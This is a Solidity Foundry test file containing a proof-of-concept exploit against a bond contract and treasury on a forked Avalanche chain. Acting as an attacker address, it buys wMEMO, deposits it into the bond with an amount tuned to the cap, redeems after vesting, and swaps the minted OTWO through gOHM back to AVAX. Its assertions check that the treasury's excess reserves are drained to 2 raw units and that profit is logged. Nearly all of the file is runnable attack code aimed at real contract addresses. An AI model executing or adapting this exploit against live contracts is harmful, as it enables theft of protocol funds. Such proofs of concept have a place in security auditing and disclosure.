// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256 newTimestamp) external;
    function envOr(string calldata, string calldata) external view returns (string memory);
}
interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function decimals() external view returns (uint8);
    function approve(address spender, uint256 amount) external returns (bool);
}
interface IWAVAX is IERC20 { function withdraw(uint256) external; }
interface IRouter {
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory);
    function swapExactAVAXForTokens(uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external payable returns (uint256[] memory);
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory);
}
interface IBond {
    function deposit(uint256 amount, uint256 maxPrice, address depositor) external returns (uint256 payout);
    function redeem(address recipient, bool stake) external returns (uint256);
    function bondPrice() external view returns (uint256);
    function payoutFor(uint256 value) external view returns (uint256);
    function terms() external view returns (uint256,uint256,uint256,uint256,uint256);
    function bondInfo(address) external view returns (uint256 payout,uint256 pricePaid,uint32 vesting,uint32 lastTime);
    function principle() external view returns (address);
    function treasury() external view returns (address);
}
interface ITreasury {
    function totalReserves() external view returns (uint256);
    function totalDebt() external view returns (uint256);
    function excessReserves() external view returns (uint256);
    function isRewardManager(address) external view returns (bool);
}

contract O2FreshTest {
    event log_named_uint(string key, uint256 val);
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 constant PIN = 104491246;
    address constant ATTACKER = address(0xBEEF);
    address constant OTWO = 0xAA2439DBAd718c9329a5893A51a708C015F76346;
    address constant gOHM = 0x321E7092a180BB43555132ec53AaA65a5bF84251;
    address constant wMEMO = 0x0da67235dD5787D67955420C84ca1cEcd4E5Bb3b;
    address constant WAVAX = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;
    address constant ROUTER = 0x60aE616a2155Ee3d9A68541Ba4544862310933d4;
    address constant BOND = 0x350c5aEe79679E239f670ca1A5E695C78329979b;
    address constant TREASURY = 0x10C12B7322Ac2c5a26bD9929ABc6e6b7997570ba;

    function setUp() public {
        string memory rpc = vm.envOr("FORK_URL", "https://avalanche-c-chain.publicnode.com");
        vm.createSelectFork(rpc, PIN);
    }

    function test_exploit_fresh_pin() public {
        uint256 excessBefore = ITreasury(TREASURY).excessReserves();
        uint256 supplyBefore = IERC20(OTWO).totalSupply();
        emit log_named_uint("block.timestamp", block.timestamp);
        emit log_named_uint("excessBefore", excessBefore);
        emit log_named_uint("otwoSupplyBefore", supplyBefore);
        emit log_named_uint("body.treasury.bondPrice", IBond(BOND).bondPrice());
        emit log_named_uint("payoutFor_212927", IBond(BOND).payoutFor(212_927));
        emit log_named_uint("payoutFor_212928", IBond(BOND).payoutFor(212_928));

        uint256 wmemoIn = 212_927_000_000_000; // value 212927 raw OTWO
        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WAVAX; pathBuy[1] = wMEMO;
        uint256[] memory amountsIn = IRouter(ROUTER).getAmountsIn(wmemoIn, pathBuy);
        uint256 avaxCost = amountsIn[0];
        emit log_named_uint("avaxCost_quote", avaxCost);

        vm.deal(ATTACKER, 1 ether);
        uint256 startAvax = ATTACKER.balance;
        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        IRouter(ROUTER).swapExactAVAXForTokens{value: avaxCost}(wmemoIn, pathBuy, ATTACKER, block.timestamp);
        emit log_named_uint("gas_buy", g0 - gasleft());
        uint256 wmemoGot = IERC20(wMEMO).balanceOf(ATTACKER);
        emit log_named_uint("wmemoGot", wmemoGot);
        g0 = gasleft();
        IERC20(wMEMO).approve(BOND, wmemoGot);
        emit log_named_uint("gas_approve_wmemo", g0 - gasleft());
        g0 = gasleft();
        uint256 payout = IBond(BOND).deposit(wmemoGot, IBond(BOND).bondPrice(), ATTACKER);
        emit log_named_uint("gas_deposit", g0 - gasleft());
        emit log_named_uint("payout_minted", payout);
        emit log_named_uint("excessAfterDeposit", ITreasury(TREASURY).excessReserves());
        (uint256 recordedPayout,, uint32 vesting, uint32 lastTime) = IBond(BOND).bondInfo(ATTACKER);
        emit log_named_uint("bondInfo_payout", recordedPayout);
        emit log_named_uint("bondInfo_vesting", vesting);
        emit log_named_uint("bondInfo_lastTime", lastTime);

        vm.warp(block.timestamp + uint256(vesting) + 1);
        g0 = gasleft();
        uint256 redeemed = IBond(BOND).redeem(ATTACKER, false);
        emit log_named_uint("gas_redeem", g0 - gasleft());
        emit log_named_uint("redeemed", redeemed);

        address[] memory path1 = new address[](2);
        path1[0] = OTWO; path1[1] = gOHM;
        g0 = gasleft();
        IERC20(OTWO).approve(ROUTER, redeemed);
        emit log_named_uint("gas_approve_otwo", g0 - gasleft());
        g0 = gasleft();
        IRouter(ROUTER).swapExactTokensForTokens(redeemed, 0, path1, ATTACKER, block.timestamp + 1200);
        emit log_named_uint("gas_swap_otwo_gohm", g0 - gasleft());
        uint256 gohmGot = IERC20(gOHM).balanceOf(ATTACKER);
        emit log_named_uint("gohmGot", gohmGot);

        address[] memory path2 = new address[](2);
        path2[0] = gOHM; path2[1] = WAVAX;
        g0 = gasleft();
        IERC20(gOHM).approve(ROUTER, gohmGot);
        emit log_named_uint("gas_approve_gohm", g0 - gasleft());
        g0 = gasleft();
        IRouter(ROUTER).swapExactTokensForTokens(gohmGot, 0, path2, ATTACKER, block.timestamp + 1200);
        emit log_named_uint("gas_swap_gohm_wavax", g0 - gasleft());
        uint256 wavaxOut = IERC20(WAVAX).balanceOf(ATTACKER);
        emit log_named_uint("wavaxGot", wavaxOut);
        g0 = gasleft();
        IWAVAX(WAVAX).withdraw(wavaxOut);
        emit log_named_uint("gas_unwrap", g0 - gasleft());
        vm.stopPrank();
        emit log_named_uint("startAvax", startAvax);
        emit log_named_uint("endAvax", ATTACKER.balance);
        emit log_named_uint("profitAvax_preGas", ATTACKER.balance - startAvax);
        emit log_named_uint("excessAfterAll", ITreasury(TREASURY).excessReserves());
        require(payout == 851_708, "unexpected payout");
        require(redeemed == 851_708, "unexpected redeem");
        require(ITreasury(TREASURY).excessReserves() == 2, "excess not drained to 2 raw");
    }

    function test_revert_over_cap_212928() public {
        // value 212928 -> payout 851712 > excess 851710, must revert
        uint256 wmemoIn = 212_928_000_000_000;
        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WAVAX; pathBuy[1] = wMEMO;
        uint256 avaxCost = IRouter(ROUTER).getAmountsIn(wmemoIn, pathBuy)[0];
        vm.deal(ATTACKER, 1 ether);
        vm.startPrank(ATTACKER);
        IRouter(ROUTER).swapExactAVAXForTokens{value: avaxCost}(wmemoIn, pathBuy, ATTACKER, block.timestamp);
        uint256 wmemoGot = IERC20(wMEMO).balanceOf(ATTACKER);
        IERC20(wMEMO).approve(BOND, wmemoGot);
        (bool ok,) = BOND.call(abi.encodeWithSignature("deposit(uint256,uint256,address)", wmemoGot, type(uint256).max, ATTACKER));
        vm.stopPrank();
        require(!ok, "over-cap deposit must revert");
        emit log_named_uint("overcap_reverted", 1);
    }

    function test_negative_controls() public {
        vm.startPrank(ATTACKER);
        (bool ok,) = TREASURY.call(abi.encodeWithSignature("mintRewards(address,uint256)", ATTACKER, 1));
        require(!ok, "attacker mintRewards must revert");
        (bool ok2,) = 0x740C516AEbF23D3A4A3D743275F9EBf25585f92F.call(abi.encodeWithSignature("distribute()"));
        require(!ok2, "distribute must revert");
        vm.stopPrank();
        address oldBond = 0x0b789992b27A5D11F861bA541Bb6844DF08839c7;
        require(IBond(oldBond).treasury() == 0xcFdd88430712350704b23c91b6cC6469fbd351F1, "old treasury");
        require(ITreasury(0xcFdd88430712350704b23c91b6cC6469fbd351F1).isRewardManager(oldBond) == false, "old bond role false");
        emit log_named_uint("negative_controls_ok", 1);
    }
}
